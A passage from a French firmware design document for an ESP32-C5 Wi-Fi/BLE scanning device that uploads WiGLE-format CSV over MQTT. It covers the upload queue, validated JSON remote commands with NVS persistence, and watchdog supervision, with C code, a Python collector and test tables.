    return ESP_ERR_TIMEOUT;
}

static double r6(double x) { return round(x * 1e6) / 1e6; }

static int summary_json(const scan_session_t *s, char *buf, size_t len)
{
    cJSON *r = cJSON_CreateObject();
    if (!r) return -1;
    cJSON_AddNumberToObject(r, "id", s->id);
    cJSON_AddNumberToObject(r, "t", (double)s->start_utc);
    cJSON_AddNumberToObject(r, "dur_ms", s->duration_ms);
    cJSON *fx = cJSON_AddArrayToObject(r, "fix");
    for (int i = 0; i < 3; i++) {
        cJSON *f = cJSON_CreateObject();
        cJSON_AddBoolToObject(f, "valid", s->fix[i].valid);
        cJSON_AddNumberToObject(f, "t_off", s->fix_t_off[i]);
        if (s->fix[i].valid) {
            cJSON_AddNumberToObject(f, "lat", r6(s->fix[i].lat));
            cJSON_AddNumberToObject(f, "lon", r6(s->fix[i].lon));
        }
        cJSON_AddItemToArray(fx, f);
    }
    cJSON_AddNumberToObject(r, "wifi", s->wifi_count);
    cJSON_AddNumberToObject(r, "wifi_ign", s->wifi_ignored);
    cJSON_AddNumberToObject(r, "ble", s->ble_count);
    cJSON_AddNumberToObject(r, "ble_ign", s->ble_ignored);
    cJSON_AddNumberToObject(r, "rows", s_rows);
    cJSON_AddNumberToObject(r, "nofix", s_nofix);
    cJSON_AddNumberToObject(r, "parts", s_parts);
    int ok = cJSON_PrintPreallocated(r, buf, (int)len - 5, false);    // 5 o de marge demandés par cJSON
    cJSON_Delete(r);
    return ok ? (int)strlen(buf) : -1;
}

static int count_lines(const char *b, int n) { int c = 0; while (n--) c += (*b++ == '\n'); return c; }

static esp_err_t send_session(const scan_session_t *s)
{
    if (s->id != s_cur_id) { s_cur_id = s->id; s_wi = s_bi = s_parts = s_rows = s_nofix = 0; }
    for (;;) {
        int wi = s_wi, bi = s_bi, skipped = 0;
        int len = wigle_chunk(s, &wi, &bi, s_buf, sizeof s_buf, &skipped);
        if (len == 0) { s_nofix += skipped; s_wi = wi; s_bi = bi; break; }
        ESP_RETURN_ON_ERROR(publish_wait(TOPIC("wigle"), s_buf, len), TAG, "#%lu message %d",
                            (unsigned long)s->id, s_parts + 1);
        s_wi = wi; s_bi = bi; s_parts++; s_nofix += skipped;
        s_rows += count_lines(s_buf, len) - 2;
        esp_task_wdt_reset();
    }
    int len = summary_json(s, s_buf, sizeof s_buf);
    if (len < 0) return ESP_ERR_NO_MEM;
    ESP_RETURN_ON_ERROR(publish_wait(TOPIC("sessions"), s_buf, len), TAG, "#%lu résumé", (unsigned long)s->id);
    ESP_LOGI(TAG, "#%lu envoyée : %d lignes WiGLE en %d messages, %d sans position",
             (unsigned long)s->id, s_rows, s_parts, s_nofix);
    g_rows += s_rows; g_nofix += s_nofix;
    return ESP_OK;
}

static void cloud_task(void *arg)
{
    ESP_ERROR_CHECK(esp_task_wdt_add(NULL));
    for (;;) {
        esp_task_wdt_reset();
        cellular_supervise();                                   // F4
        supervision_tick();                                     // F14
        if (!cloud_is_connected()) { vTaskDelay(pdMS_TO_TICKS(1000)); continue; }

        xSemaphoreTake(s_lock, portMAX_DELAY);
        s_busy = s_count ? s_order[0] : -1;
        xSemaphoreGive(s_lock);
        if (s_busy < 0) { vTaskDelay(pdMS_TO_TICKS(1000)); continue; }

        esp_err_t err = send_session(&s_pool[s_busy]);
        xSemaphoreTake(s_lock, portMAX_DELAY);
        if (err == ESP_OK) { s_count--; memmove(s_order, s_order + 1, (size_t)s_count); g_sent++; }
        s_busy = -1;                                            // jamais jetée pendant l'envoi : toujours en tête
        xSemaphoreGive(s_lock);
        if (err != ESP_OK) { g_failed++; vTaskDelay(pdMS_TO_TICKS(2000)); }
    }
}

esp_err_t cloud_task_start(void)                                // avant session_start()
{
#if CONFIG_SPIRAM
    s_pool = heap_caps_calloc(POOL, sizeof(scan_session_t), MALLOC_CAP_SPIRAM);
#else
    s_pool = heap_caps_calloc(POOL, sizeof(scan_session_t), MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
#endif
    s_lock = xSemaphoreCreateMutex();
    if (!s_pool || !s_lock) return ESP_ERR_NO_MEM;
    const esp_app_desc_t *a = esp_app_get_description();
    snprintf(s_hdr, sizeof s_hdr, "WigleWifi-1.6,appRelease=%s,model=ESP32-C5,release=%s,device=%s,display=,"
             "board=%s,brand=Espressif,star=Sol,body=3,subBody=0\n"
             "MAC,SSID,AuthMode,FirstSeen,Channel,Frequency,RSSI,CurrentLatitude,CurrentLongitude,"
             "AltitudeMeters,AccuracyMeters,RCOIs,MfgrId,Type\n", a->version, a->idf_ver, DEVICE_ID, BOARD_NAME);
    wigle_init(s_hdr);
    ESP_LOGI(TAG, "file : %d sessions de %u o (%s)", CLOUD_QUEUE_LEN, (unsigned)sizeof(scan_session_t),
             esp_ptr_external_ram(s_pool) ? "PSRAM" : "RAM interne");
    return xTaskCreate(cloud_task, "cloud_task", CLOUD_TASK_STACK, NULL, CLOUD_TASK_PRIO, NULL) == pdPASS
           ? ESP_OK : ESP_ERR_NO_MEM;
}

int cloud_queue_len(void) { return s_count; }
```

**Mise en œuvre retenue (écarts avec le code ci-dessus).**
- Pool et `cloud_task` dans `cloud/queue.c` (pas `telemetry.c`) ; `cloud_queue_init()` est appelée par `cloud_start()`, avant `session_start()`. `s_buf` (4 Ko) est alloué en PSRAM, pas en RAM interne statique ; en-tête WiGLE 400 o (≈ 340 o utilisés).
- PUBACK : `mqtt.c` garde les 8 derniers identifiants acquittés (`cloud_puback_seen(mid)`) au lieu d'un seul `s_last_puback_id`, pour qu'un PUBACK d'un autre message (`ack` F13, `online`) ne masque pas celui attendu. `publish_wait()` abandonne dès la déconnexion (reprise au même message). `message_retransmit_timeout` porté à 5 s (`MQTT_RETRANSMIT_MS`) : la valeur par défaut d'1 s renvoie des doublons sur une 4G lente.
- Coordonnées (7 décimales) et précision (1 décimale) écrites en virgule fixe par des entiers : sortie bornée, sans `%f`.
- `cellular_supervise()` reste dans la boucle de `main` jusqu'à F14 : une récupération du modem peut bloquer ≈ 45 s, plus que le TWDT de 30 s de `cloud_task`.
- Résumé : champ `time_valid` en plus. `cloud_get_queue_stats()` donne envoyées / jetées / échecs / lignes / nofix / en attente.
- Tests F12-T1 à T3 sur la carte (`selftest_f12`, `CONFIG_APP_SELFTEST`) plutôt que sur PC. Côté serveur, `server/` remplace `wigle_collect.py` (export CSV depuis le tableau de bord, doublons QoS 1 éliminés par l'adresse et l'heure).

**Dimensionnement.** Les valeurs utilisées ici (`WIFI_MAX`, `BLE_MAX`, `CLOUD_QUEUE_LEN`, `MSG_MAX_BYTES`, `GNSS_UERE_M`, `GNSS_DEFAULT_ACC_M`, `BOARD_NAME`, `CLOUD_TASK_STACK`, `CLOUD_TASK_PRIO`) sont dans le bloc consolidé de `app_config.h` (début du document) ; ne pas les redéfinir. Le choix dépend de `CONFIG_SPIRAM` : avec PSRAM, 31 emplacements × 10,8 Ko ≈ 335 Ko en PSRAM ; sans PSRAM, 4 × 6,3 Ko ≈ 25 Ko de RAM interne.

Avec PSRAM, la file couvre 30 sessions : 30 min de coupure en mode continu à 60 s par session, 2 h 30 à l'intervalle par défaut. Sans PSRAM, 3 sessions seulement.

**Outil de collecte** — `tools/wigle_collect.py` (PC ; `pip install paho-mqtt`). Non créé dans le projet : remplacé par le tableau de bord `server/` (bouton « Export WiGLE CSV ») ; gardé ici comme alternative minimale.

```python
# Usage : python tools/wigle_collect.py broker.exemple ecole/esp32c5-01
# Ajoute chaque message WiGLE reçu à wardrive.csv, en-têtes une seule fois ; le fichier se téléverse tel quel.
import os, sys
import paho.mqtt.client as mqtt

host, base, path = sys.argv[1], sys.argv[2], "wardrive.csv"

def on_message(client, userdata, msg):
    lines = msg.payload.splitlines(keepends=True)        # octets : SSID non UTF-8 conservés
    first = not os.path.exists(path) or os.path.getsize(path) == 0
    with open(path, "ab") as f:
        f.writelines(lines if first else lines[2:])

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.on_message = on_message
client.connect(host)
client.subscribe(base + "/wigle", qos=1)
client.loop_forever()
```

**Flux détaillé (F12-10, optionnel).** Même découpage que `wigle_chunk()`, une ligne JSON par observation sur `ecole/<id>/ext`, clée par l'adresse pour être jointe aux lignes WiGLE côté serveur :

```
{"s":17,"w":"a4:2b:b0:11:22:33","phy":"n,ac,ax","bw":80,"ch2":1,"pc":"CCMP","gc":"CCMP","cc":"FR","ftm":"r"}
{"s":17,"b":"d0:03:df:c1:ed:ad","kind":"rpa","fl":"conn,scan,rsp,ext","tx":-8,"app":0,"uuid":["fe9f"]}
```

**Étapes de dev**

1. `wigle.c` sur PC : compiler avec `-DHOST_TEST` et un `types.h` d'essai, tests F12-T1 à F12-T3.
2. Pool et `cloud_session_begin()` / `commit()` ; `cloud_task` qui publie sans attendre de PUBACK.
3. PUBACK, reprise par curseurs, résumé JSON en dernier.
4. Export CSV depuis le tableau de bord `server/` ; téléversement d'un premier fichier sur un compte WiGLE de test (F12-T4).
5. Tests hors ligne et file pleine (F12-T5, F12-T6).
6. Optionnel : flux `ext`.

**Points d'attention.** Les noms d'énumérations `WIFI_AUTH_*` et `WIFI_CIPHER_TYPE_*` varient un peu selon les versions d'ESP-IDF : compiler contre `esp_wifi_types_generic.h` de ta version et compléter le `switch`. `CLOUD_QUEUE_LEN` doit valoir au moins 2 (la tête en cours d'envoi n'est jamais jetée). Le pool est alloué une seule fois au démarrage : si l'allocation échoue, réduire `WIFI_MAX`, `BLE_MAX` ou la file, ne jamais allouer à chaque session. Un message QoS 1 reste dans l'outbox d'esp-mqtt jusqu'au PUBACK : avec `MSG_MAX_BYTES` = 4 Ko, l'outbox monte à 4 Ko par message en vol. En cas de PUBACK perdu, le message est renvoyé : WiGLE fusionne les observations en double, le résumé permet de les compter. `%.7f` sur un `double` sans FPU coûte quelques dizaines de µs par valeur : sans importance à cette cadence. Garder `strftime` et `gmtime_r` (pas `localtime`) : WiGLE attend de l'UTC.

**Logs.** I : taille et emplacement de la file au démarrage ; `#17 envoyée : 84 lignes WiGLE en 3 messages, 0 sans position`. W : file pleine (session perdue), publication refusée. E : échec d'un message (avec son numéro), résumé impossible.

**Debug.** `mosquitto_sub -t 'ecole/esp32c5-01/wigle' | head` montre un message brut ; `wardrive.csv` s'ouvre dans un tableur pour vérifier colonnes et guillemets. Comparer `rows` du résumé au nombre de lignes reçues pour détecter un message perdu. `nofix` élevé = problème de GNSS (F7), pas d'export.

**RAM.** Pool : (`CLOUD_QUEUE_LEN` + 1) × `sizeof(scan_session_t)`, voir le dimensionnement. Statiques : `s_buf` 4 Ko, en-tête 320 o. Pile de `cloud_task` : environ 850 o dans `wigle_chunk()` (mesuré par `-fstack-usage` sur PC), plus cJSON pour le résumé ; 4 Ko suffisent, à confirmer par `diag_print_stack()`.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F12-T1 | Unitaire | Sur PC : session à deux positions (t = 0 s et 20 s), Wi-Fi « Café, "libre" » vu à 17 s sur la voie 149, WPA2-PSK CCMP. | Ligne identique à l'exemple (guillemets doublés, 5745 MHz, heure 12:33:17, position de t = 20 s). |
| F12-T2 | Unitaire | `wigle_freq_mhz()` pour les voies 1, 13, 14, 36, 165 ; `wifi_caps_str()` (F8) pour chaque mode. | 2412, 2472, 2484, 5180, 5825 ; capacités conformes au tableau du code. |
| F12-T3 | Unitaire | Session pleine (64 Wi-Fi + 128 BLE) avec un tampon de 4 096 o, puis sans aucune position. | 1) 6 messages, chacun ≤ 4 096 o et commençant par les deux en-têtes, 192 lignes au total. 2) 0 message, 192 `nofix`. |
| F12-T4 | Système | `wardrive.csv` d'une sortie de 30 min téléversé sur un compte WiGLE de test. | Fichier traité sans erreur ; réseaux et appareils BLE visibles sur la carte à l'endroit du parcours. |
| F12-T5 | Système | Intervalle 60 s, antenne retirée 5 min puis remise. | Toutes les sessions reçues dans l'ordre ; pour chacune, lignes reçues = `rows` du résumé. |
| F12-T6 | Robustesse | File pleine (coupure plus longue que la file), puis retour du réseau. | Les plus récentes reçues ; pertes égales au compteur et journalisées ; la session en cours d'envoi n'est jamais perdue. |
| F12-T7 | Robustesse | Coupure d'antenne pendant l'envoi du 2e message d'une session. | Reprise au 2e message ; au plus un message en double ; résumé envoyé une fois. |
| F12-T8 | Endurance | 24 h en mode continu. | Somme des `rows` = lignes de `wardrive.csv` (à la marge des doublons comptés) ; minimum de RAM stable. |

## F13 — Commandes à distance et réglages persistants (NVS)

**Objectif.** Recevoir des commandes JSON sur `ecole/<id>/cmd`, les valider, les exécuter, répondre sur `ecole/<id>/ack`, et conserver l'intervalle choisi après redémarrage.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F13-01 | Commandes `scan`, `interval` (`s` entier), `config` (réglages de session), `status` ; réponse sur `ack` en moins de 2 s avec `ok`, `cmd` et l'éventuel `rid` recopié. | DOIT | T |
| F13-02 | JSON invalide → `{"ok":false,"err":"json"}` ; commande inconnue → `err: "unknown"` ; valeur hors bornes → `err: "range"`, sans aucun changement. | DOIT | T |
| F13-03 | Les réglages acceptés (`interval`, `wifi_passes`, `ble_ms`, `passive_only`) sont écrits en NVS (seulement s'ils changent) et relus au démarrage ; une valeur stockée invalide est remplacée par la valeur par défaut avec un W. | DOIT | T |
| F13-04 | Le traitement d'une commande ne bloque pas la tâche MQTT : aucune commande AT, aucune attente (< 50 ms). | DOIT | T |
| F13-05 | Messages retenus, fragmentés ou de plus de 512 o ignorés (W). | DOIT | T |
| F13-06 | `cloud` ne dépend pas de `session` : `main` fournit le traitement par `cloud_set_command_handler()`. | DOIT | I |
| F13-07 | Jeton partagé (`"token"`) exigé sur chaque commande. | PEUT | T |

**Possible / pas possible.** Sans TLS ni identifiants sur le broker, n'importe qui peut envoyer une commande : le firmware se limite donc à des commandes sans danger (pas de redémarrage, pas de mise à jour, pas d'effacement), toutes bornées. Un jeton (F13-07) circule en clair sans TLS : il écarte les erreurs de manipulation, pas un attaquant. Pas de garantie d'exécution unique : une commande QoS 1 peut être livrée deux fois ; `scan` et `interval` sont conçues pour que deux exécutions donnent le même résultat. Une commande envoyée pendant que le boîtier est hors ligne est perdue (session MQTT non persistante).

**Fonctionnement.** `MQTT_EVENT_DATA` (F11) appelle `commands_on_data()`. Celle-ci filtre (retenu, fragmenté, taille), analyse le JSON avec `cJSON_ParseWithLength()` (le contenu n'est pas terminé par `\0`), lit `cmd`, appelle le handler fourni par `main`, complète la réponse et la publie sur `ack`. Le handler ne fait que des actions instantanées : notifier `scan_task`, changer une variable, lire des compteurs déjà à jour.

| Commande | Effet | Réponse |
| --- | --- | --- |
| `{"cmd":"scan","rid":7}` | Notification `NOTIF_SCAN_NOW` | `{"rid":7,"cmd":"scan","ok":true}` |
| `{"cmd":"interval","s":60}` | `session_set_interval(60)`, sauvegarde NVS | `{"cmd":"interval","s":60,"ok":true}` |
| `{"cmd":"interval","s":5}` | Aucun | `{"cmd":"interval","ok":false,"err":"range"}` |
| `{"cmd":"config","s":0,"wifi_passes":1,"ble_ms":5000,"passive_only":false}` | `session_set_config()` (champs absents inchangés, tout ou rien), sauvegarde NVS | `{"cmd":"config","interval":0,"wifi_passes":1,"ble_ms":5000,"passive_only":false,"ok":true}` |
| `{"cmd":"config","wifi_passes":4}` | Aucun | `{"cmd":"config","ok":false,"err":"range"}` |
| `{"cmd":"status"}` | Aucun | État complet (F14) |
| `{"cmd":"reboot"}` | Aucun | `{"cmd":"reboot","ok":false,"err":"unknown"}` |

**Implémentation** — `components/cloud/commands.c`

```c
#include <string.h>
#include "cJSON.h"
#include "cloud_priv.h"

// CMD_MAX_BYTES : app_config.h (inclus par cloud_priv.h)
static const char *TAG = "cmd";
static cloud_cmd_handler_t s_handler;   // esp_err_t (*)(const char *cmd, const cJSON *req, cJSON *rep)

void cloud_set_command_handler(cloud_cmd_handler_t fn) { s_handler = fn; }

static const char *err_code(esp_err_t e)
{
    return e == ESP_ERR_NOT_FOUND ? "unknown" : e == ESP_ERR_INVALID_ARG ? "range" : "internal";
}

void commands_on_data(esp_mqtt_event_handle_t e)            // tâche MQTT : rester court
{
    if (e->retain) { ESP_LOGW(TAG, "commande retenue ignorée"); return; }
    if (e->current_data_offset != 0 || e->data_len != e->total_data_len || e->data_len > CMD_MAX_BYTES) {
        ESP_LOGW(TAG, "message fragmenté ou trop long (%d o) ignoré", e->total_data_len);
        return;
    }
    cJSON *req = cJSON_ParseWithLength(e->data, e->data_len);
    cJSON *rep = cJSON_CreateObject();
    if (!rep) { cJSON_Delete(req); return; }

    const cJSON *cmd = cJSON_GetObjectItemCaseSensitive(req, "cmd");
    const cJSON *rid = cJSON_GetObjectItemCaseSensitive(req, "rid");
    if (rid) cJSON_AddItemToObject(rep, "rid", cJSON_Duplicate(rid, false));

    if (!cJSON_IsString(cmd)) {
        cJSON_AddFalseToObject(rep, "ok");
        cJSON_AddStringToObject(rep, "err", "json");
        ESP_LOGW(TAG, "JSON invalide : %.*s", e->data_len, e->data);
    } else {
        cJSON_AddStringToObject(rep, "cmd", cmd->valuestring);
        esp_err_t err = s_handler ? s_handler(cmd->valuestring, req, rep) : ESP_ERR_NOT_FOUND;
        cJSON_AddBoolToObject(rep, "ok", err == ESP_OK);
        if (err != ESP_OK) cJSON_AddStringToObject(rep, "err", err_code(err));
        ESP_LOGI(TAG, "%s -> %s", cmd->valuestring, err == ESP_OK ? "ok" : err_code(err));
    }

    char *out = cJSON_PrintUnformatted(rep);
    if (out) { esp_mqtt_client_publish(g_mqtt, TOPIC("ack"), out, 0, 1, 0); cJSON_free(out); }
    cJSON_Delete(rep);
    cJSON_Delete(req);                                        // NULL accepté
}
```

`main/app_main.c` (`main` déclare `REQUIRES cjson` en plus des composants)

```c
static esp_err_t on_command(const char *cmd, const cJSON *req, cJSON *rep)
{
    if (strcmp(cmd, "scan") == 0) { session_request_now(); return ESP_OK; }
    if (strcmp(cmd, "interval") == 0) {
        const cJSON *s = cJSON_GetObjectItemCaseSensitive(req, "s");
        if (!cJSON_IsNumber(s) || s->valuedouble != (double)(uint32_t)s->valuedouble) return ESP_ERR_INVALID_ARG;
        ESP_RETURN_ON_ERROR(session_set_interval((uint32_t)s->valuedouble), "main", "interval");
        cJSON_AddNumberToObject(rep, "s", session_get_interval());
        return ESP_OK;
    }
    if (strcmp(cmd, "status") == 0) { app_status_json(rep); return ESP_OK; }   // F14
    return ESP_ERR_NOT_FOUND;
}
```

Persistance, ajoutée à `session.c` (F10) :

```c
static void settings_load(void)                          // appelée au début de session_start()
{
    nvs_handle_t h; uint32_t v;
    if (nvs_open("cfg", NVS_READONLY, &h) != ESP_OK) return;    // premier démarrage : rien à lire
    if (nvs_get_u32(h, "interval", &v) == ESP_OK) {
        if ((v == 0 || v >= 60) && v <= 3600) s_interval_s = v;
        else ESP_LOGW(TAG, "intervalle stocké invalide (%lu), défaut %d s", (unsigned long)v, SCAN_INTERVAL_S);
    }
    nvs_close(h);
    ESP_LOGI(TAG, "intervalle %lu s", (unsigned long)s_interval_s);
}

static void settings_save_interval(uint32_t v)            // appelée par session_set_interval() si v change
{
    nvs_handle_t h;
    if (nvs_open("cfg", NVS_READWRITE, &h) != ESP_OK) return;
    if (nvs_set_u32(h, "interval", v) != ESP_OK || nvs_commit(h) != ESP_OK) ESP_LOGW(TAG, "intervalle non sauvegardé");
    nvs_close(h);
}
```

**Étapes de dev**

1. `commands_on_data()` avec un handler qui répond toujours `unknown` ; vérifier la réponse sur `ack`.
2. `on_command()` dans `main` : `scan`, puis `interval`, puis `status` (avec un `app_status_json()` minimal en attendant F14).
3. Persistance : `settings_load()`, `settings_save_interval()` ; test F13-T3.
4. Tests de robustesse F13-T2, F13-T4.
5. Optionnel : jeton.

**Mise en œuvre retenue (écarts avec le code ci-dessus).**
- Sauvegarde NVS de l'intervalle par `scan_task` (sur `NOTIF_RECONF` et après chaque session), jamais dans `on_command()` : le handler tourne dans la tâche MQTT, dont la pile est en PSRAM (F11), inaccessible pendant une écriture flash. `session_set_interval()` ne fait que changer la variable et notifier.
- `settings_load()` dans `session_start()` ; l'option de dev `CONFIG_APP_SESSION_INTERVAL_S` est appliquée après, et sauvegardée comme une commande.
- Jeton F13-07 non retenu : l'ACL du broker n'autorise que le compte `server` à publier sur `cmd`.
- Profondeur JSON limitée à 4 avant `cJSON_ParseWithLength()` (cJSON est récursif, pile MQTT de 6 Ko) ; `rid` recopié seulement s'il est nombre ou chaîne.
- `cloud_cmd_handler_t` déclaré avec `struct cJSON` (déclaration anticipée) : `cloud.h` ne dépend pas de cJSON. `app_status_json()` dans `main/status.c` dès F13 : version, uptime, démarrages, cause du reset, RAM interne (libre, min, plus gros bloc), PSRAM, IP, MQTT, compteurs de liaison, intervalle, file et compteurs d'envoi ; signal et âge du fix en F14 (valeurs en cache, pas de commande AT).

**Points d'attention.** Une commande publiée en « retenu » par erreur serait ré-exécutée à chaque reconnexion : d'où le filtre `e->retain` ; pour l'effacer côté broker, publier un message vide retenu sur `cmd`. `cJSON_Parse()` (sans `WithLength`) lirait au-delà du tampon. `valuedouble` est un `double` : refuser 60.5 ou −1 avant la conversion en entier. `status` ne doit pas envoyer de commande AT : il lit des valeurs mises à jour par `cloud_task` (F14). Ne pas écrire en NVS si la valeur ne change pas (usure inutile).

**Logs.** I : `cmd: interval -> ok`. W : JSON invalide (contenu affiché), commande retenue, message trop long, intervalle stocké invalide.

**Debug.** `mosquitto_pub -t ecole/esp32c5-01/cmd -m '{"cmd":"status","rid":1}'` puis `mosquitto_sub -t ecole/esp32c5-01/ack -v`. Lire la NVS depuis le PC : `idf.py partition-table` donne l'offset de `nvs`, puis `parttool.py read_partition --partition-name nvs` et `nvs_tool.py` (outil ESP-IDF) pour décoder.

**RAM.** Analyse et réponse : arbres cJSON de quelques centaines d'octets, libérés aussitôt ; `status` produit environ 400 o.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F13-T1 | Système | `scan`, `interval` 60, `status`, chacun avec un `rid`. | Réponses correctes en < 2 s, `rid` recopié ; session lancée ; intervalle appliqué. |
| F13-T2 | Robustesse | `hello`, `{}`, `{"cmd":42}`, `{"cmd":"reboot"}`, `interval` avec `s` = 5, 4000, 60.5, "60". | `err` = json, json, json, unknown, range × 4 ; aucun changement d'état ; aucun plantage. |
| F13-T3 | Intégration | `interval` 90, redémarrage. | Log au démarrage `intervalle 90 s` ; sessions toutes les 90 s. |
| F13-T4 | Robustesse | Commande `scan` publiée retenue, puis reconnexion. | Ignorée (W) ; aucune session supplémentaire. |
| F13-T5 | Robustesse | 50 commandes `scan` en 5 s. | Au plus 2 sessions supplémentaires ; 50 réponses ; RAM stable. |
| F13-T6 | Inspection | `idf.py build` après ajout de `#include "session.h"` dans `cloud`. | Le build échoue (dépendance non déclarée). |

## F14 — Supervision : watchdog, état, endurance

**Objectif.** Détecter et récupérer un blocage, garder une trace exploitable de tout plantage, publier un état de santé complet sur demande, et prouver par un test de 24 h que le firmware tient (G-05).

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F14-01 | Watchdog de tâches (TWDT) actif, 30 s, surveillant `scan_task` et `cloud_task` ; dépassement = panic puis redémarrage. | DOIT | T |
| F14-02 | Tout plantage laisse un core dump en flash, lisible après coup avec `idf.py coredump-info`. | DOIT | T |
| F14-03 | Une ligne de santé I toutes les 5 min (uptime, RAM, file, compteurs, signal). | DOIT | D |
| F14-04 | La commande `status` renvoie : version, uptime, démarrages, cause du dernier reset, RAM (libre, min, plus gros bloc), piles minimales, état IP et MQTT, signal, âge du dernier fix, intervalle, file et compteurs. | DOIT | T |
| F14-05 | Si le plus gros bloc libre reste sous `HEAP_CRIT_BYTES` pendant 10 min, redémarrage contrôlé avec cause journalisée. | DEVRAIT | T |
| F14-06 | IP présente mais MQTT déconnecté depuis plus de 15 min : relance du client MQTT. | DEVRAIT | T |
| F14-07 | 24 h de fonctionnement sans redémarrage inexpliqué et sans baisse continue du minimum de RAM. | DOIT | T, A |

**Possible / pas possible.** Le watchdog détecte une tâche qui ne s'exécute plus, pas une tâche qui tourne mais fait n'importe quoi. Il ne sauve pas un modem figé (c'est F4). Un redémarrage perd la file en RAM : il reste un dernier recours. Le core dump ne contient que la RAM au moment du plantage, pas l'historique des logs. Un reset `BROWNOUT` est un problème d'alimentation (pics du modem), pas du firmware : aucun code ne le corrige. Le test de 24 h réduit le risque, il ne prouve pas l'absence de fuite très lente.

**Fonctionnement.** Le TWDT est un minuteur du système : chaque tâche inscrite (`esp_task_wdt_add`) doit appeler `esp_task_wdt_reset()` au moins toutes les 30 s ; sinon il affiche les tâches fautives puis déclenche un panic. Le gestionnaire de panic affiche registres et pile d'appels, écrit le core dump dans la partition `coredump`, puis redémarre ; au démarrage suivant, F1 affiche `reset TASK_WDT` ou `PANIC`. `supervision_tick()` est appelée chaque seconde par `cloud_task` : elle rafraîchit les valeurs en cache (signal), écrit la ligne de santé, et applique F14-05 et F14-06.

**Configuration** (`sdkconfig.defaults`, commun)

```
CONFIG_ESP_TASK_WDT_EN=y
CONFIG_ESP_TASK_WDT_INIT=y
CONFIG_ESP_TASK_WDT_TIMEOUT_S=30
CONFIG_ESP_TASK_WDT_PANIC=y
CONFIG_ESP_TASK_WDT_CHECK_IDLE_TASK_CPU0=y
CONFIG_ESP_COREDUMP_ENABLE_TO_FLASH=y
CONFIG_ESP_COREDUMP_DATA_FORMAT_ELF=y
CONFIG_ESP_SYSTEM_PANIC_PRINT_REBOOT=y
```

**Implémentation** — code de référence ; dans le projet : `main/supervision.c`, appelée par la boucle de `main` (écarts listés plus bas)

```c
#include "esp_timer.h"
#include "esp_heap_caps.h"
#include "esp_system.h"
#include "cloud_priv.h"
#include "cellular.h"
#include "diag.h"
#include "app_config.h"            // HEAP_CRIT_BYTES (8192)

static const char *TAG = "sup";
static int s_rssi_dbm;                     // lu par status, jamais d'AT dans le handler MQTT
static int64_t s_low_since, s_mqtt_lost_since;
static uint32_t s_tick;

int cloud_cached_rssi(void) { return s_rssi_dbm; }

void supervision_tick(void)
{
    int64_t now = esp_timer_get_time();
    s_tick++;

    if (s_tick % 60 == 0 && cellular_is_connected()) {           // signal : une fois par minute
        int dbm;
        if (cellular_get_signal_dbm(&dbm) == ESP_OK) s_rssi_dbm = dbm;
    }

    if (s_tick % 300 == 0) {                                      // santé : toutes les 5 min
        ESP_LOGI(TAG, "up=%llds q=%d sent=%lu lost=%lu fail=%lu rssi=%d",
                 now / 1000000, cloud_queue_len(), (unsigned long)g_sent,
                 (unsigned long)g_dropped, (unsigned long)g_failed, s_rssi_dbm);
        diag_print_mem("sup");
        diag_print_stack("cloud_task", NULL);
#if CONFIG_FREERTOS_GENERATE_RUN_TIME_STATS      // debug seulement (F2)
        diag_print_tasks();
#endif
    }

    size_t big = heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL);   // F14-05
    if (big >= HEAP_CRIT_BYTES) s_low_since = 0;
    else if (s_low_since == 0) { s_low_since = now; ESP_LOGW(TAG, "plus gros bloc %u o", (unsigned)big); }
    else if (now - s_low_since > 600LL * 1000000) {
        ESP_LOGE(TAG, "RAM fragmentée depuis 10 min : redémarrage");
        esp_restart();
    }

    if (!cellular_is_connected() || cloud_is_connected()) s_mqtt_lost_since = 0;   // F14-06
    else if (s_mqtt_lost_since == 0) s_mqtt_lost_since = now;
    else if (now - s_mqtt_lost_since > 900LL * 1000000) {
        ESP_LOGW(TAG, "IP sans MQTT depuis 15 min : relance du client");
        esp_mqtt_client_stop(g_mqtt);
        esp_mqtt_client_start(g_mqtt);
        s_mqtt_lost_since = now;
    }
}
```

`main/status.c` : `app_status_json()` vit dans `main`, seul endroit qui voit tous les composants (la placer dans `core` créerait des dépendances circulaires).

```c
void app_status_json(cJSON *r)
{
    const esp_app_desc_t *a = esp_app_get_description();
    cJSON_AddStringToObject(r, "fw", a->version);
    cJSON_AddNumberToObject(r, "up_s", (double)(esp_timer_get_time() / 1000000));
    cJSON_AddNumberToObject(r, "boots", g_boot_count);                       // F1
    cJSON_AddStringToObject(r, "reset", diag_reset_str(esp_reset_reason())); // F1
    cJSON_AddNumberToObject(r, "heap", heap_caps_get_free_size(MALLOC_CAP_INTERNAL));
    cJSON_AddNumberToObject(r, "heap_min", heap_caps_get_minimum_free_size(MALLOC_CAP_INTERNAL));
    cJSON_AddNumberToObject(r, "heap_big", heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL));
    cJSON_AddBoolToObject(r, "ip", cellular_is_connected());
    cJSON_AddBoolToObject(r, "mqtt", cloud_is_connected());
    cJSON_AddNumberToObject(r, "rssi", cloud_cached_rssi());
    cJSON_AddNumberToObject(r, "fix_age_s", gps_last_fix_age_s());           // -1 si jamais
    cJSON_AddNumberToObject(r, "interval", session_get_interval());
    cJSON_AddNumberToObject(r, "queue", cloud_queue_len());
    cloud_stats_json(r);            // sent, lost, fail, connexions
    cellular_stats_json(r);         // reconnexions, redémarrages matériels (F4)
}
```

`diag_reset_str()` est le `reset_str()` de F1 rendu public ; `gps_last_fix_age_s()` mémorise `esp_timer_get_time()` à chaque fix valide dans `gps_read()`. Le `on_command()` de F13 appelle `app_status_json(rep)`.

**Mise en œuvre retenue (écarts avec le code ci-dessus).**
- `supervision_tick()` vit dans `main/supervision.c` et est appelée chaque seconde par la boucle de `main`, à côté de `cellular_supervise()`, pas par `cloud_task` : la lecture du signal passe par le canal AT (bloquant jusqu'à 2 s), et une récupération du modem peut bloquer ≈ 45 s ; `main` n'est pas inscrite au TWDT. `cloud` reste ainsi sans dépendance vers `cellular`. Relance MQTT par `cloud_restart()`.
